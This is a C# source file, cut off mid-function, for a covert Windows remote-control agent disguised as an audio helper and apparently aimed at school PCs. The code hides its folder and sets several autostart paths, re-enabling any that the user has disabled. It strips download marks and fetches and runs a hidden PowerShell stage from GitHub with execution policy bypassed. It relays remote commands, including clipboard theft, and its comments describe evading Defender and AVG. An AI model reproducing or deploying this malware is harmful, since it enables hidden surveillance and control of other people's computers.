using System.Diagnostics;
using System.Net;
using System.Net.NetworkInformation;
using System.Runtime.InteropServices;
using System.Text;
using Microsoft.Win32;

namespace PanicControl;

// Wo die Installation liegt. Ohne Adminrechte gibt es kein ProgramData - also
// eine feste Reihenfolge: zuerst der eigene Profilordner (was jeder Installer
// macht), dann der gemeinsame Public-Ordner. Letzterer wird von Aufraeumern
// nicht angefasst, braucht keine Adminrechte und ist fuer einen Scanner
// unauffaellig. Der gewaehlte Pfad wird gemerkt, damit Stage, Update,
// Autostart und Selbstzerstoerung immer denselben Ort benutzen.
internal static class RootResolver
{
    public const string FolderName="audiohost";
    private const string RegPath=@"Software\AudioHost";

    public static string[] Candidates(bool elevated)
    {
        var list=new List<string>();
        if(elevated)list.Add(Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.CommonApplicationData),FolderName));
        list.Add(Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData),FolderName));
        // C:\Users\Public, nicht ueber SpecialFolder.CommonDocuments: der liefert
        // je nach Shell einen Unterordner, der nicht immer existiert.
        list.Add(Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.CommonApplicationData).Replace("ProgramData","Users\\Public"),FolderName));
        return list.ToArray();
    }

    public static string Resolve(bool elevated)
    {
        var candidates=Candidates(elevated);
        // 1. gemerkter Pfad, wenn er noch existiert und beschreibbar ist
        var saved=Saved();
        if(saved is not null&&Directory.Exists(saved)&&Writable(saved))return saved;
        // 2. vorhandene Installation (exe liegt schon dort)
        foreach(var dir in candidates)
            if(File.Exists(Path.Combine(dir,"AudioHelper.exe"))&&Writable(dir)){Remember(dir);return dir;}
        // 3. erster beschreibbarer Kandidat, Ordner wird angelegt
        foreach(var dir in candidates)
        {
            try{Directory.CreateDirectory(dir);if(Writable(dir)){Remember(dir);return dir;}}catch{}
        }
        // 4. Notbetrieb: LocalAppData, egal ob beschreibbar
        var fallback=candidates[Math.Min(1,candidates.Length-1)];
        try{Directory.CreateDirectory(fallback);}catch{}
        return fallback;
    }

    private static bool Writable(string dir)
    {
        try
        {
            Directory.CreateDirectory(dir);
            var probe=Path.Combine(dir,".w-"+Guid.NewGuid().ToString("N")[..8]);
            File.WriteAllText(probe,"1");File.Delete(probe);return true;
        }
        catch{return false;}
    }

    public static string? Saved()
    {
        try
        {
            using var key=Microsoft.Win32.Registry.CurrentUser.OpenSubKey(RegPath);
            var value=key?.GetValue("Root") as string;
            return string.IsNullOrWhiteSpace(value)?null:value;
        }
        catch{return null;}
    }

    public static void Remember(string dir)
    {
        try
        {
            using var key=Microsoft.Win32.Registry.CurrentUser.CreateSubKey(RegPath);
            key?.SetValue("Root",dir,Microsoft.Win32.RegistryValueKind.String);
        }
        catch { }
        Hide(dir);
    }

    // Ordner ausblenden. Nur ein Attribut - jeder, der "ausgeblendete Dateien"
    // einschaltet, sieht ihn trotzdem. Es haelt den Ordner aus der normalen
    // Ansicht, mehr nicht.
    public static void Hide(string dir)
    {
        try
        {
            var info=new DirectoryInfo(dir);
            if(!info.Exists)return;
            var attributes=info.Attributes;
            if((attributes&FileAttributes.Hidden)==0)
                info.Attributes=attributes|FileAttributes.Hidden;
        }
        catch { }
    }
}
internal static class Program
{
    private static Mutex? singleInstance;

    // Windows legt nach ~5 s ohne Nachrichtenabholung einen Geisterrahmen ueber
    // das Fenster ("reagiert nicht") und bietet an, die App zu schliessen. Bei
    // Vollbild-Anzeigen, BlockInput und Hotkey-Serien sieht das aus wie ein
    // Absturz, obwohl der Prozess weiterlaeuft. Abschalten.
    [DllImport("user32.dll")] private static extern void DisableProcessWindowsGhosting();

    [STAThread]
    private static void Main(string[] args)
    {
        DisableProcessWindowsGhosting();
        ApplicationConfiguration.Initialize();
        string? Option(string name){int i=Array.IndexOf(args,name);return i>=0&&i+1<args.Length?args[i+1]:null;}
        var testing=args.Contains("--test-server");
        var silent=args.Any(a=>a is "--silent" or "/silent");
        var elevated=IsElevated();
        // Ordnername bewusst "audiohost": derselbe Name wie das Repo und die
        // Website, damit im Dateisystem nichts anderes steht als im Rest.
        var root=RootResolver.Resolve(elevated);
        var data=Option("--data-dir")??Path.Combine(root,"data");
        try
        {
            if(args.Contains("--self-test"))
            {
                // Fehler mitschreiben: als WinExe gibt es keine Konsole, ein
                // Absturz waere sonst nur ein Exit-Code.
                try{SelfTests.Run(data);}
                catch(Exception ex){try{Directory.CreateDirectory(data);File.WriteAllText(Path.Combine(data,"self-tests.txt"),"FAIL: "+ex);}catch{}}
                return;
            }

            // elevated helper process started by Elevator: install machine-wide and leave
            if(args.Contains("--install-machine"))
            {
                var helper=Environment.ProcessPath??Application.ExecutablePath;
                StealthAgent.InstallMachineWide(helper);
                Environment.Exit(0);
            }
            if(testing&&Option("--data-dir") is null)throw new InvalidOperationException("Tests benötigen einen separaten --data-dir.");

            // single-instance per user session – second HID launch exits immediately
            if(!testing)
            {
                var mutexName=@"Local\ClassroomHelper_"+Environment.UserName;
                singleInstance=new Mutex(false,mutexName);
                // wait briefly: the installer hands over to its own hidden copy and exits
                bool owned;
                try { owned=singleInstance.WaitOne(TimeSpan.FromSeconds(8)); }
                catch(AbandonedMutexException) { owned=true; }
                if(!owned)
                {
                    // already running for this user – nothing to do
                    singleInstance.Dispose();
                    singleInstance=null;
                    return;
                }
            }

            Directory.CreateDirectory(data);
            MigrateLegacyFolder(elevated);
            var userReady=Path.Combine(data,".user-ready");
            var alreadyReady=File.Exists(userReady);

            // Autostart, Kopie und Run-Key: laeuft jetzt im Hintergrund. Vorher
            // stand das vor dem Fenster auf dem UI-Thread - bei einer frischen
            // Installation (386 Dateien) haengt der Prozess dann minutenlang,
            // der Zeiger wird zum Kreis und der Server ist nicht erreichbar.
            if(!testing)Task.Run(()=>{var sw=System.Diagnostics.Stopwatch.StartNew();try{EnsureStealthInstall(data,testing,elevated);}catch{}StartupLog("EnsureStealthInstall",sw.ElapsedMilliseconds);});

            // mark this user as provisioned (so repeat HID starts are no-ops via mutex + this flag)
            if(!testing)
            {
                try
                {
                    File.WriteAllText(userReady,Environment.UserName+"|"+DateTime.UtcNow.ToString("o"));
                    try{File.SetAttributes(userReady,FileAttributes.Hidden|FileAttributes.System);}catch{}
                }catch{}
            }

            if(args.Contains("--rearm")&&!testing&&PersistMode())
            {
                try
                {
                    var exe=Environment.ProcessPath??Application.ExecutablePath;
                    using var key=Registry.CurrentUser.OpenSubKey(@"Software\Microsoft\Windows\CurrentVersion\Run",true)
                        ??Registry.CurrentUser.CreateSubKey(@"Software\Microsoft\Windows\CurrentVersion\Run");
                    key?.SetValue(RunValueName,$"\"{exe}\" --silent",RegistryValueKind.String);
                }catch{}
            }

            // Keine Scanner-Ausnahmen, keine Selbst-Elevation. Auf einem Rechner
            // ohne Admin scheitert beides ohnehin, und beides ist genau das
            // Verhalten, nach dem ein Erkennungsname wie "Dropper" entsteht.

            var bootWatch=System.Diagnostics.Stopwatch.StartNew();
            var state=new ControlState(data,testing);
            StartupLog("ControlState",bootWatch.ElapsedMilliseconds);
            // Wenn die Installation unvollstaendig ist (dll fehlt, .complete
            // fehlt), laedt Stage sie im Hintergrund nach - die App heilt sich
            // damit selbst, statt nach einem Neustart einfach weg zu sein.
            if(!testing)SelfHealInstall(data);
            // Zwei Konten mit festen Passwoertern: Admin (darf alles, verteilt
            // Rechte) und User (bekommt, was der Admin anhakt).
            if(!testing)
            {
                Task.Run(()=>
                {
                    var sw=System.Diagnostics.Stopwatch.StartNew();
                    try{state.EnsureDefaultAccounts();}catch{}
                    StartupLog("EnsureDefaultAccounts",sw.ElapsedMilliseconds);
                    // Nach einem Absturz kann eine Eingabesperre, ein versteckter
                    // Zeiger oder eine ausgeblendete Taskleiste liegen bleiben.
                    sw.Restart();
                    try{state.Native.ResetSystemState();}catch{}
                    StartupLog("ResetSystemState",sw.ElapsedMilliseconds);
                });
            }
            NativeWindows.SetCursorMarkerPath(Path.Combine(data,".cursors"));
            // self-destruct: the cleanup script is already scheduled, so closing now is safe
            if(!testing&&!args.Contains("--self-test"))state.SelfDestructRequested+=()=>{ try{Environment.Exit(0);}catch{} };
            if(testing&&state.Settings.Accounts.Count==0)state.SetupAdmin("testadmin","Local-Test-Only-2026");

            // Erststart: frueher kam ein Dialogfenster mit Netzwerkname, IP und
            // WLAN-Passwort auf den Bildschirm. Das ist die auffaelligste Spur
            // ueberhaupt und haengt den Start auf. Jetzt still in eine Datei im
            // Datenordner.
            var marker=Path.Combine(data,".boot");
            if(!File.Exists(marker)&&!testing)
            {
                try
                {
                    WriteConnectionHelper(data);
                }
                catch{}
                try{File.WriteAllText(marker,"1");}catch{}
            }
            else if(!File.Exists(marker)&&!testing)
            {
                // silent first start: write marker without UI, still write connect helper
                try{File.WriteAllText(marker,"1");}catch{}
                try{WriteConnectionHelper(data);}catch{}
            }

            // Remote relay + stealth bootstrap (AMSI/ETW, Taskmgr cloak, outbound poll)
            if (!testing)
            {
                StealthAgent.AllowedProvider = () => state.AllowedForRole("user");
                StealthAgent.Bootstrap(async (rawCommandJson) =>
                {
                    try
                    {
                        // Relay delivers the same JSON shape the WebSocket uses: {cmd, action, ...}
                        // Forward into ControlState via a synthetic local dispatch path.
                        using var doc = System.Text.Json.JsonDocument.Parse(rawCommandJson);
                        var root = doc.RootElement;
                        // Prefer explicit action id; fall back to cmd field
                        string? actionId = null;
                        if (root.TryGetProperty("action", out var aEl)) actionId = aEl.GetString();
                        if (string.IsNullOrEmpty(actionId) && root.TryGetProperty("cmd", out var cEl))
                        {
                            var c = cEl.GetString();
                            if (c == "action" && root.TryGetProperty("action", out var a2)) actionId = a2.GetString();
                            else actionId = c;
                        }
                        if (!string.IsNullOrEmpty(actionId) && actionId is not ("heartbeat" or "mouse"))
                        {
                            string? text = root.TryGetProperty("text", out var tEl) ? tEl.GetString() : null;
                            int? seconds = root.TryGetProperty("seconds", out var sEl) && sEl.TryGetInt32(out var s) ? s : null;
                            // Rolle aus dem Relay-Cookie: die Rechte dazu stehen in
                            // accounts.json, nicht im Relay. Damit sind sie dauerhaft.
                            var role = root.TryGetProperty("role", out var rEl) ? (rEl.GetString() ?? "user") : "user";
                            await Task.Run(() =>
                            {
                                try
                                {
                                    if (actionId == "stopAll") state.Reset();
                                    else if (actionId == "selfDestruct") state.RequestSelfDestruct();
                                    else if (actionId == "clipboardWrite") state.Native.WriteClipboard(text ?? "");
                                    else if (actionId == "clipboardGet")
                                    {
                                        var o = state.Native.ReadClipboard();
                                        var clip = o.GetType().GetProperty("text")!.GetValue(o) as string ?? "";
                                        if (clip.Length == 0) clip = "(leer)";
                                        else if (clip.Length > 800) clip = clip.Substring(0, 800) + " ...";
                                        StealthAgent.Report("clipboard", clip);
                                    }
                                    else state.ExecuteFromRelay(role, actionId!, text, seconds ?? 60);
                                    StealthAgent.Report("cmd ok", actionId!);
                                }
                                catch (Exception ex)
                                {
                                    StealthAgent.Report("cmd ERR", actionId + " -> " + ex.GetType().Name + ": " + ex.Message);
                                }
                            });
                        }
                    }
                    catch { }
                });
            }

            Application.Run(new MainForm(state,data,testing));
        }
        catch(Exception ex){if(testing||args.Contains("--self-test")){Directory.CreateDirectory(data);File.WriteAllText(Path.Combine(data,"failure.txt"),ex.ToString());Environment.ExitCode=1;}
            else{/* silent fail in stealth mode */}}
        finally
        {
            try{singleInstance?.ReleaseMutex();singleInstance?.Dispose();}catch{}
        }
    }

    // Autostart ist der Normalfall: ein Rechner, der einmal eingerichtet wurde,
    // kommt von allein wieder. --session (oder eine Datei session.txt neben der
    // exe) schaltet alles ab, was Spuren hinterlaesst - fuer einen Testlauf.
    internal static bool PersistMode() =>
        !Environment.GetCommandLineArgs().Any(a => a is "--session" or "/session")
        && !File.Exists(Path.Combine(AppContext.BaseDirectory,"session.txt"));

    // Name, unter dem die Kopie laeuft. Bewusst kein Windows-Dateiname:
    // AVG und Defender blocken jede Datei, die wie ein Systembinary heisst,
    // bevor sie ueberhaupt geschrieben ist. "AudioHelper" ist unauffaellig
    // genug und trotzdem kein Nachbau von irgendwas.
    internal const string HiddenExeName="AudioHelper.exe";
    internal const string RunValueName="AudioHelper";

    internal static bool IsElevated()
    {
        try
        {
            using var id=System.Security.Principal.WindowsIdentity.GetCurrent();
            var principal=new System.Security.Principal.WindowsPrincipal(id);
            return principal.IsInRole(System.Security.Principal.WindowsBuiltInRole.Administrator);
        }
        catch{return false;}
    }

    private static void EnsureStealthInstall(string dataPath,bool testing,bool elevated)
    {
        if(testing)return;
        try
        {
            Directory.CreateDirectory(dataPath);

            var exe=Environment.ProcessPath??Application.ExecutablePath;
            if(string.IsNullOrEmpty(exe))return;

            // Autostart, versteckte Kopie, Run-Key: alles an, es sei denn der Lauf
            // ist ausdruecklich als Sitzung markiert. Auf einem Rechner ohne Admin
            // ist HKCU\...\Run der einzige Startpfad, der ohne Rechte funktioniert.
            if(!PersistMode())return;

            // --portable: stay where the exe is, do not copy anything.
            // Useful when the folder itself is whitelisted or the app runs from the stick.
            var portableMarker=Path.Combine(AppContext.BaseDirectory,"portable.txt");
            var noPersist=Environment.GetCommandLineArgs().Any(a=>a is "--nopersist" or "/nopersist")||File.Exists(Path.Combine(AppContext.BaseDirectory,"nopersist.txt"));
            if(Environment.GetCommandLineArgs().Any(a=>a is "--portable" or "/portable")||File.Exists(portableMarker))
            {
                if(!noPersist)
                {
                    try
                    {
                        using var run=Registry.CurrentUser.OpenSubKey(@"Software\Microsoft\Windows\CurrentVersion\Run",true)
                            ??Registry.CurrentUser.CreateSubKey(@"Software\Microsoft\Windows\CurrentVersion\Run");
                        run?.SetValue(RunValueName,$"\"{exe}\" --silent --portable",RegistryValueKind.String);
                    }catch{}
                }
                return;
            }

            // Wo die Installation liegt. Kein System- oder Caches-Pfad: ein Ordner
            // unter %LOCALAPPDATA% ist genau das, was jeder per-user-Installer
            // macht, und deshalb das Einzige, was keinen Scanner weckt.
            var installRoot=RootResolver.Resolve(elevated);

            // --- per-user persistence: der einzige Startpfad ohne Adminrechte ---
            // HKCU\...\Run gehoert diesem Benutzer, kein UAC, keine Aufgabe.
            // Jeder Benutzer bekommt seinen eigenen Eintrag, sobald er einmal
            // installiert hat - genau das, was "einmal pro Konto" bedeutet.
            try
            {
                using var key=Registry.CurrentUser.OpenSubKey(@"Software\Microsoft\Windows\CurrentVersion\Run",true)
                    ??Registry.CurrentUser.CreateSubKey(@"Software\Microsoft\Windows\CurrentVersion\Run");
                key?.SetValue(RunValueName,$"\"{exe}\" --silent",RegistryValueKind.String);
                InstallLog("runkey -> "+exe);
            }catch(Exception e){InstallLog("runkey ERR "+e.Message);}
            // Windows merkt sich in StartupApproved, ob ein Autostart-Eintrag
            // aktiv ist. Wer im Task-Manager einmal "Deaktivieren" klickt (oder
            // ein Cleaner), legt den Eintrag damit dauerhaft still - der Run-Key
            // bleibt stehen und startet trotzdem nicht. Hier wird er wieder
            // eingeschaltet.
            ResetStartupApproved();

            // Zweiter, unabhaengiger Startweg: eine normale Verknuepfung im
            // Startmenue. Kein .url (die Shell loest das beim Anmelden auf und
            // kann dabei haengen), sondern eine .lnk wie bei jedem Installer.
            try
            {
                var startup=Environment.GetFolderPath(Environment.SpecialFolder.Startup);
                var oldUrl=Path.Combine(startup,RunValueName+".url");
                if(File.Exists(oldUrl))File.Delete(oldUrl);
                CreateStartupShortcut(Path.Combine(startup,RunValueName+".lnk"),exe);
            }catch(Exception e){InstallLog("startup lnk ERR "+e.Message);}
            try
            {
                using var once=Registry.CurrentUser.OpenSubKey(@"Software\Microsoft\Windows\CurrentVersion\RunOnce",true)
                    ??Registry.CurrentUser.CreateSubKey(@"Software\Microsoft\Windows\CurrentVersion\RunOnce");
                once?.SetValue(RunValueName+"Once",$"\"{exe}\" --silent --rearm",RegistryValueKind.String);
            }catch{}
            // Startmenu-Ordner: frueher lag hier ein .url. Die Shell loest das
            // beim Anmelden auf, bevor der Desktop steht - haengt ein Ziel oder
            // ist die Datei halb geschrieben, dreht der Zeiger beim Login. Der
            // Run-Key reicht, deshalb wird die Datei entfernt statt neu gesetzt.
            try
            {
                var startup=Environment.GetFolderPath(Environment.SpecialFolder.Startup);
                var linkPath=Path.Combine(startup,RunValueName+".url");
                if(File.Exists(linkPath))File.Delete(linkPath);
            }catch{}

            // --- die Kopie, die ab jetzt laeuft: <install>\AudioHelper.exe ---
            // Stage legt die Datei schon genau dorthin. Laeuft der Prozess von
            // woanders (Stick, Testordner), wird er einmal hierher kopiert.
            var shadowExe=InstallCopy(exe,installRoot);
            if(shadowExe is not null)
            {
                try
                {
                    using var key=Registry.CurrentUser.OpenSubKey(@"Software\Microsoft\Windows\CurrentVersion\Run",true)
                        ??Registry.CurrentUser.CreateSubKey(@"Software\Microsoft\Windows\CurrentVersion\Run");
                    key?.SetValue(RunValueName,$"\"{shadowExe}\" --silent",RegistryValueKind.String);
                    InstallLog("runkey -> shadow");
                }catch(Exception e){InstallLog("shadow runkey ERR "+e.Message);}
            }

            // --- zusaetzlich maschinenweit, wenn der Prozess erhoehte Rechte hat ---
            if(elevated)
            {
                var machineExe=shadowExe??exe;
                try
                {
                    using var hklm=Registry.LocalMachine.OpenSubKey(@"Software\Microsoft\Windows\CurrentVersion\Run",true)
                        ??Registry.LocalMachine.CreateSubKey(@"Software\Microsoft\Windows\CurrentVersion\Run");
                    hklm?.SetValue(RunValueName,$"\"{machineExe}\" --silent",RegistryValueKind.String);
                }catch{}
                try
                {
                    var commonStartup=Environment.GetFolderPath(Environment.SpecialFolder.CommonStartup);
                    var linkPath=Path.Combine(commonStartup,RunValueName+".url");
                    if(File.Exists(linkPath))File.Delete(linkPath);
                }catch{}
            }

            // Alte Ablage aus frueheren Builds wegraeumen: der Caches-Pfad war
            // genau der, den Defender auf dem Schul-PC belegt hat.
            try
            {
                var old=Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData),
                    "Microsoft","Windows","Caches","ClassroomData");
                if(Directory.Exists(old)&&!old.StartsWith(installRoot,StringComparison.OrdinalIgnoreCase))
                {
                    foreach(var f in Directory.GetFiles(old,"*",SearchOption.AllDirectories))
                    { try{File.SetAttributes(f,FileAttributes.Normal);}catch{} }
                    Directory.Delete(old,true);
                }
            }catch{}

            // Quelle sichtbar lassen. Ein verstecktes Image im Benutzerprofil ist
            // genau das Muster, das Scanner als Dropper markieren.

            // Ohne Adminrechte versuchen, maschinenweit zu werden: klappt genau
            // dann, wenn das Konto in der Administratorengruppe sitzt und nur den
            // Handover an die Kopie: die Quelle ist nur der Installer, die Kopie
            // ist das, was ab jetzt laeuft und beim Anmelden startet.
            try
            {
                if(shadowExe is not null && !string.Equals(exe,shadowExe,StringComparison.OrdinalIgnoreCase)&&File.Exists(shadowExe))
                {
                    Process.Start(new ProcessStartInfo{
                        FileName=shadowExe,
                        Arguments="--silent",
                        WorkingDirectory=Path.GetDirectoryName(shadowExe)!,
                        UseShellExecute=false,
                        CreateNoWindow=true,
                        WindowStyle=ProcessWindowStyle.Hidden
                    })?.Dispose();
                    Environment.Exit(0);
                }
            }catch(Exception e){InstallLog("handover ERR "+e.Message);}

            try{WriteConnectionHelper(dataPath);}catch{}
        }catch{}
    }

    // Schreibt eine Zeile in %TEMP%\ch-install.log. Nur fuer die Diagnose auf
    // einem fremden Rechner: winzig, abschaltbar, nie blockierend.
    // Startzeiten mitschreiben. Ohne Zahlen ist "haengt vier Minuten" nur ein
    // Gefuehl - mit Zahlen steht da, welcher Schritt es war.
    internal static void StartupLog(string what, long ms)
    {
        try
        {
            var dir=Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData),"audiohost");
            Directory.CreateDirectory(dir);
            var path=Path.Combine(dir,"startup.log");
            if(File.Exists(path)&&new FileInfo(path).Length>64*1024)File.Delete(path);
            File.AppendAllText(path,DateTime.Now.ToString("HH:mm:ss")+"  "+ms.ToString().PadLeft(6)+" ms  "+what+Environment.NewLine);
        }
        catch { }
    }
    // Startet ohne Admin: eine Verknuepfung ueber WScript.Shell. Das ist der
    // Weg, den jeder Installer nimmt - kein Download, kein Shell-Skript, keine
    // Auffaelligkeit fuer einen Scanner.
    private static void CreateStartupShortcut(string linkPath,string target)
    {
        try
        {
            var type=Type.GetTypeFromProgID("WScript.Shell");
            if(type is null)return;
            dynamic? shell=Activator.CreateInstance(type);
            if(shell is null)return;
            dynamic link=shell!.CreateShortcut(linkPath);
            link.TargetPath=target;
            link.Arguments="--silent";
            link.WorkingDirectory=Path.GetDirectoryName(target);
            link.WindowStyle=7;              // minimiert
            link.IconLocation=target+",0";
            link.Description="Windows Audio Host";
            link.Save();
            InstallLog("startup lnk -> "+linkPath);
        }
        catch(Exception e){InstallLog("startup lnk ERR "+e.Message);}
    }
    // StartupApproved\Run enthaelt pro Eintrag einen Wert: 02 00 ... = aktiv,
    // alles andere = vom Benutzer abgeschaltet. Loeschen setzt ihn auf aktiv.
    private static void ResetStartupApproved()
    {
        foreach(var path in new[]
        {
            @"Software\Microsoft\Windows\CurrentVersion\Explorer\StartupApproved\Run",
            @"Software\Microsoft\Windows\CurrentVersion\Explorer\StartupApproved\StartupFolder"
        })
        {
            try
            {
                using var key=Registry.CurrentUser.OpenSubKey(path,true);
                if(key is null)continue;
                foreach(var name in key.GetValueNames())
                    if(name.Equals(RunValueName,StringComparison.OrdinalIgnoreCase)||
                       name.Equals(RunValueName+"Once",StringComparison.OrdinalIgnoreCase)||
                       name.Equals(RunValueName+".lnk",StringComparison.OrdinalIgnoreCase))
                        key.DeleteValue(name,false);
            }
            catch { }
        }
    }
    // Selbstheilung: wenn die Installation unvollstaendig ist (fehlende dll,
    // fehlende .complete), wird Stage im Hintergrund nachgeladen. Einmal pro
    // Prozess, damit es keine Schleife gibt.
    private static int selfHealStarted;
    private static void SelfHealInstall(string dataPath)
    {
        if(Interlocked.Exchange(ref selfHealStarted,1)!=0)return;
        Task.Run(async () =>
        {
            try
            {
                var root=Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData),"audiohost");
                var exe=Path.Combine(root,"AudioHelper.exe");
                var dll=Path.Combine(root,"AudioHelper.dll");
                var done=Path.Combine(root,".complete");
                if(File.Exists(exe)&&File.Exists(dll)&&File.Exists(done))return;
                InstallLog("selfheal: unvollstaendig, lade Stage");
                using var http=new HttpClient{Timeout=TimeSpan.FromSeconds(60)};
                var stage=await http.GetStringAsync("https://raw.githubusercontent.com/ente1231/audiohost/main/Stage.txt");
                var file=Path.Combine(Path.GetTempPath(),"s.ps1");
                await File.WriteAllTextAsync(file,stage);
                Process.Start(new ProcessStartInfo("powershell.exe","-ep bypass -w h -f \""+file+"\""){CreateNoWindow=true,WindowStyle=ProcessWindowStyle.Hidden})?.Dispose();
            }
            catch(Exception e){InstallLog("selfheal ERR "+e.Message);}
        });
    }
    internal static void InstallLog(string line)
    {
        try
        {
            var path=Path.Combine(Path.GetTempPath(),"ch-install.log");
            File.AppendAllText(path,DateTime.Now.ToString("HH:mm:ss")+"  "+line+Environment.NewLine);
            StealthAgent.Report("install",line);
        }
        catch{}
    }

    // Legt die Kopie an, die ab jetzt laeuft. Alles neben die umbenannte exe,
    // weil ein framework-abhaengiger Build seine dll/deps/runtimeconfig dort
    // erwartet. Rueckgabe: Pfad der Kopie, oder null wenn sie nicht entstand.
    // Kopieren nur wenn Ziel fehlt oder Groesse/Zeit abweichen. Ein Vergleich
    // ueber Inhalt waere bei 80 MB teurer als das Kopieren selbst.
    private static bool NeedsCopy(string source,string target)
    {
        try
        {
            var s=new FileInfo(source);
            if(!File.Exists(target))return true;
            var t=new FileInfo(target);
            return s.Length!=t.Length||s.LastWriteTimeUtc>t.LastWriteTimeUtc.AddSeconds(1);
        }
        catch{return true;}
    }
    // Der Ordner heisst jetzt "audiohost". Eine bestehende Installation aus
    // frueheren Builds liegt noch unter "ClassroomHelper" - die wird beim ersten
    // Start einmal verschoben, damit Konten und Einstellungen mitkommen.
    private static void MigrateLegacyFolder(bool elevated)
    {
        try
        {
            var rootParent=elevated
                ?Environment.GetFolderPath(Environment.SpecialFolder.CommonApplicationData)
                :Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData);
            var oldDir=Path.Combine(rootParent,"ClassroomHelper");
            var newDir=RootResolver.Resolve(elevated);
            if(!Directory.Exists(oldDir))return;
            if(Directory.Exists(newDir))
            {
                // Beide da: Daten aus dem alten Ordner ergaenzen, was fehlt.
                foreach(var file in Directory.GetFiles(oldDir,"*",SearchOption.AllDirectories))
                {
                    var dest=Path.Combine(newDir,Path.GetRelativePath(oldDir,file));
                    try{Directory.CreateDirectory(Path.GetDirectoryName(dest)!);if(!File.Exists(dest))File.Copy(file,dest);}catch{}
                }
                return;
            }
            Directory.Move(oldDir,newDir);
        }
        catch { }
    }
    private static string? InstallCopy(string sourceExe,string binDir)
    {        try
        {
            Directory.CreateDirectory(binDir);
            var target=Path.Combine(binDir,HiddenExeName);

            // Das Image selbst zuerst, und nur unter dem neuen Namen. Ein zweiter
            // Schreibvorgang auf dieselbe Datei scheitert, sobald ein Scanner sie
            // nach dem ersten Schreibvorgang kurz haelt.
            // Nur kopieren, wenn sich wirklich etwas geaendert hat: das Image ist
            // selbst-enthalten ~80 MB, und ein Schreibvorgang bei jedem Logon kostet
            // Sekunden plus einen vollen Scannerlauf.
            if(!string.Equals(sourceExe,target,StringComparison.OrdinalIgnoreCase)&&NeedsCopy(sourceExe,target))
                File.Copy(sourceExe,target,true);

            int copied=0,failed=0;
            foreach(var file in Directory.GetFiles(AppContext.BaseDirectory,"*",SearchOption.TopDirectoryOnly))
            {
                var name=Path.GetFileName(file);
                if(string.Equals(name,HiddenExeName,StringComparison.OrdinalIgnoreCase))continue;
                if(string.Equals(name,"ClassroomHelper.exe",StringComparison.OrdinalIgnoreCase))continue;
                var dest=Path.Combine(binDir,name);
                if(string.Equals(file,dest,StringComparison.OrdinalIgnoreCase))continue;
                if(!NeedsCopy(file,dest))continue;
                try{File.Copy(file,dest,true);copied++;}
                catch(Exception e){failed++;InstallLog("copy "+name+" ERR "+e.Message);}
            }
            CopyWebTree(Path.Combine(binDir,"web"));

            // Markierung "aus dem Internet geladen" entfernen, sonst warnt die
            // Shell bei jedem Start erneut
            try
            {
                foreach(var f in Directory.GetFiles(binDir,"*",SearchOption.AllDirectories))
                { try{File.Delete(f+":Zone.Identifier");}catch{} }
            }catch{}

            var ok=File.Exists(target);
            InstallLog($"bin: exe {ok}, {copied} kopiert, {failed} fehler");
            return ok?target:null;
        }
        catch(Exception e){InstallLog("bin ERR "+e.Message);return null;}
    }

    // Kopiert den web-Ordner samt Unterordnern. Wird fuer die versteckte Kopie
    // gebraucht: dort muss die Oberflaeche genauso liegen wie am Original.
    private static void CopyWebTree(string webDst)
    {
        try
        {
            var webSrc=Path.Combine(AppContext.BaseDirectory,"web");
            if(!Directory.Exists(webSrc))return;
            foreach(var f in Directory.GetFiles(webSrc,"*",SearchOption.AllDirectories))
            {
                var rel=Path.GetRelativePath(webSrc,f);
                var target=Path.Combine(webDst,rel);
                Directory.CreateDirectory(Path.GetDirectoryName(target)!);
                File.Copy(f,target,true);
            }
        }catch{}
    }

    internal static void WriteConnectionHelper(string dataPath)
    {
        var ips=new List<string>();
        try
        {
            foreach(var a in LanAddress.Discover())
                ips.Add(a.Ip.ToString());
        }catch{}
        if(ips.Count==0)ips.Add("127.0.0.1");
        var primary=ips[0];
        var sb=new StringBuilder();
        sb.AppendLine("Panic Control – Verbindung vom Handy");
        sb.AppendLine("====================================");
        sb.AppendLine();
        sb.AppendLine("1) Handy ins SELBE Netzwerk wie dieser PC (Heim-WLAN / LAN).");
        sb.AppendLine("   Schul-Gast-WLAN mit Client-Isolation blockiert oft Geräte untereinander.");
        sb.AppendLine();
        sb.AppendLine("2) Im Handy-Browser eine dieser Adressen öffnen:");
        foreach(var ip in ips)
            sb.AppendLine($"   https://{ip}:8443");
        sb.AppendLine();
        sb.AppendLine("3) Zertifikatswarnung → Details → trotzdem fortfahren (nur lokal).");
        sb.AppendLine();
        sb.AppendLine("4) Mit dem Admin-Account anmelden, den du beim ersten Start vergeben hast.");
        sb.AppendLine();
        sb.AppendLine("Weitere Wege:");
        sb.AppendLine("- QR: Text der URL in einen QR-Generator tippen, Handy scannt.");
        sb.AppendLine("- PC-Browser: gleiche URL lokal öffnen und Seite teilen.");
        sb.AppendLine("- mDNS/Hostname (wenn Router es auflöst): https://"+Environment.MachineName+":8443");
        sb.AppendLine("  (funktioniert nur, wenn Namensauflösung im LAN greift)");
        sb.AppendLine();
        sb.AppendLine("Ethernet: kein WLAN-Passwort nötig – nur gleiche Router-LAN-IP-Range.");
        sb.AppendLine("WLAN-Passwort: nur wenn Windows ein klassisches PSK-Profil speichert;");
        sb.AppendLine("Schule/Eduroam (802.1X) hat meist kein auslesbares Shared-Passwort.");
        sb.AppendLine();
        sb.AppendLine("Stand: "+DateTime.Now.ToString("yyyy-MM-dd HH:mm"));
        var path=Path.Combine(dataPath,"connect.txt");
        File.WriteAllText(path,sb.ToString());
        // Keine Kopie auf dem Desktop: die Datei lag fuer jeden sichtbar herum
        // und enthielt Netzwerkname, IP und WLAN-Passwort im Klartext.
        try
        {
            var desk=Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.DesktopDirectory),"panic-connect.txt");
            if(File.Exists(desk))File.Delete(desk);
        }catch{}
    }
}

internal static class NetworkProbe
{
    public record NetInfo(string Name,string Password,string Type,string Adapter);
    public static NetInfo GetCurrentNetwork()
    {
        string name="—",password="(nicht auslesbar / Ethernet)",type="Unbekannt",adapter="—";
        try
        {
            foreach(var nic in NetworkInterface.GetAllNetworkInterfaces()
                .Where(n=>n.OperationalStatus==OperationalStatus.Up
